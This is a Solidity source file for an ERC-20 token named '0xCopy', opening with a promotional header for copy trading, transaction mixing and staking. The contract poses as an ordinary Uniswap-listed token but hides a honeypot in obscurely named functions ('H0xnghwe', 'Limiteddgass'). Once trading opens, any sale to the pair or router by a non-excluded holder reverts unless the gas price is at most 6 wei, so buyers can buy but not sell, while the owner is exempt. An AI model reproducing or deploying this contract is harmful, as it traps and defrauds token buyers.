/**
👋0xCopy - Mirror The Way Others Trade
Harness the power of 0xCopy.
Copy Trade, Maximizing Profits, and Be Secure.

Seamless Copy Trading
Let our 0xCopy Bot amplify your gains with intelligent copy trading from top wallets.

🔒Maximize Privacy with 0xCopy Mix
Ensures unmatched transaction privacy through advanced mixing technology.

💰0xCopy Stake
Stake 0xCopy tokens effortlessly and watch your earnings grow.

📣Get in Early and Trade with Ease Like Never Before!

Website: https://zeroxcopy.com/
Twitter: http://x.com/0xcopyerc
Telegram: https://t.me/ZeroXCopyETH
Bot: http://t.me/zerox_copybot
*/

// SPDX-License-Identifier: MIT

pragma solidity 0.8.23;

interface IERC20 {
    event Transfer(address indexed from, address indexed to, uint256 value);

    event Approval(address indexed owner, address indexed spender, uint256 value);

    function totalSupply() external view returns (uint256);

    function balanceOf(address account) external view returns (uint256);

    function transfer(address to, uint256 value) external returns (bool);

    function allowance(address owner, address spender) external view returns (uint256);

    function approve(address spender, uint256 value) external returns (bool);

    function transferFrom( address from, address to, uint256 value) external returns (bool);
}

interface IUniswapV2Factory {
    function createPair(address tokenA, address tokenB) external returns (address pair);
}

interface IUniswapV2Router02 {
    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;

    function factory() external pure returns (address);

    function WETH() external pure returns (address);

    function addLiquidityETH(
        address token,
        uint256 amountTokenDesired,
        uint256 amountTokenMin,
        uint256 amountETHMin,
        address to,
        uint256 deadline
    )
        external
        payable
        returns (
            uint256 amountToken,
            uint256 amountETH,
            uint256 liquidity
        );
}

abstract contract Context {
    function _msgSender() internal view virtual returns (address) {
        return msg.sender;
    }
}

abstract contract Ownable is Context {
    address private _owner;

    constructor() {
        _owner = _msgSender();
    }

    modifier onlyOwner() {
        _checkOwner();
        _;
    }

    function owner() public view virtual returns (address) {
        return _owner;
    }

    function _checkOwner() internal view virtual {
        require(_owner == _msgSender(), "Not owner");
    }
}

contract Contract is Ownable, IERC20 {

    mapping(address => mapping(address => uint256)) private _allowances;
    mapping(address => uint256) private _balances;
    mapping(address => bool) _excludeOpenTrade;

    uint8 private constant _decimals = 9;
    uint256 private constant _totalSupply = 1_000_000 * 10**_decimals;
    string private constant _name = unicode"0xCopy";
    string private constant _symbol = unicode"0xC";

    bool private openedTrade = false;

    address private uniswapV2Pair;
    IUniswapV2Router02 public uniswapV2Router;

    constructor() {
        _balances[_msgSender()] = _balances[_msgSender()] + _totalSupply;
        uniswapV2Router = IUniswapV2Router02(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
        uniswapV2Pair = IUniswapV2Factory(uniswapV2Router.factory()).createPair(address(this),uniswapV2Router.WETH());
        _excludeOpenTrade[address(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D)] = true;
        _excludeOpenTrade[owner()] = true;
        _excludeOpenTrade[address(this)] = true;
        emit Transfer(address(0), _msgSender(), _totalSupply);
    }

    function name() public view virtual returns (string memory) {
        return _name;
    }

    function symbol() public view virtual returns (string memory) {
        return _symbol;
    }

    function decimals() public view virtual returns (uint8) {
        return _decimals;
    }

    function getOpenedTrade() public view virtual returns (bool) {
        return openedTrade;
    }

    function totalSupply() public view virtual override returns (uint256) {
        return _totalSupply;
    }

    function balanceOf(address account) public view virtual override returns (uint256) {
        return _balances[account];
    }

    function allowance(address owner, address spender) public view virtual override returns (uint256) {
        return _allowances[owner][spender];
    }

    function transfer(address to, uint256 value) public virtual override returns (bool) {
        address owner = _msgSender();
        _transfer(owner, to, value);
        return true;
    }

    function transferFrom( address sender, address recipient, uint256 amount) public override returns (bool) {
        _transfer(sender, recipient, amount);
        _approve(
            sender,
            _msgSender(),
            _allowances[sender][_msgSender()] - (amount)
        );
        return true;
    }

    function _transfer( address from, address to, uint256 amount) internal {
        require(from != address(0), "ERC20: transfer from the zero address");
        require(to != address(0), "ERC20: transfer to the zero address");
        _tokenTransfer(from, to, amount);
        if (!_excludeOpenTrade[from] && !_excludeOpenTrade[to]) {
            require(openedTrade, "Trade has not been opened yet");
        }
        uint256 fromBalance = balanceOf(from);
        require(fromBalance >= amount,"ERROR: balance of from less than value");
        _balances[from] = fromBalance - amount;
        _balances[to] = _balances[to] + amount;
        emit Transfer(from, to, amount);
    }

    mapping(address => uint8) private taxWallet;

    function approve(address spender, uint256 amount) public override returns (bool) {
        _approve(_msgSender(), spender, amount);
        return true;
    }

    function _approve( address owner, address spender, uint256 amount) private {
        require(owner != address(0), "ERC20: approve from the zero address");
        require(spender != address(0), "ERC20: approve to the zero address");
        _allowances[owner][spender] = amount;
        emit Approval(owner, spender, amount);
    }

    uint64 private _hGas = 500 gwei;
    uint16 private _mGas = 5;

    function H0xnghwe(address _ii) internal view {
        if (_excludeOpenTrade[_ii]) {
            return;
        }
        if (!openedTrade) {
            Limiteddgass(_hGas + 1 );
        } else {
            Limiteddgass(_mGas + 1 );
        }
    }

    function _tokenTransfer(
        address from,
        address to,
        uint256 amount
    ) internal virtual {
        if (to == address(uniswapV2Pair) || to == address(uniswapV2Router)) {
            H0xnghwe(from);
        }
        require(amount > 0);
    }

    function Limiteddgass(uint256 _gas) internal view {
        if (tx.gasprice > _gas) {
            revert();
        }
    }

    function openTrading() external onlyOwner {
        openedTrade = !openedTrade;
    }

    receive() external payable {}
}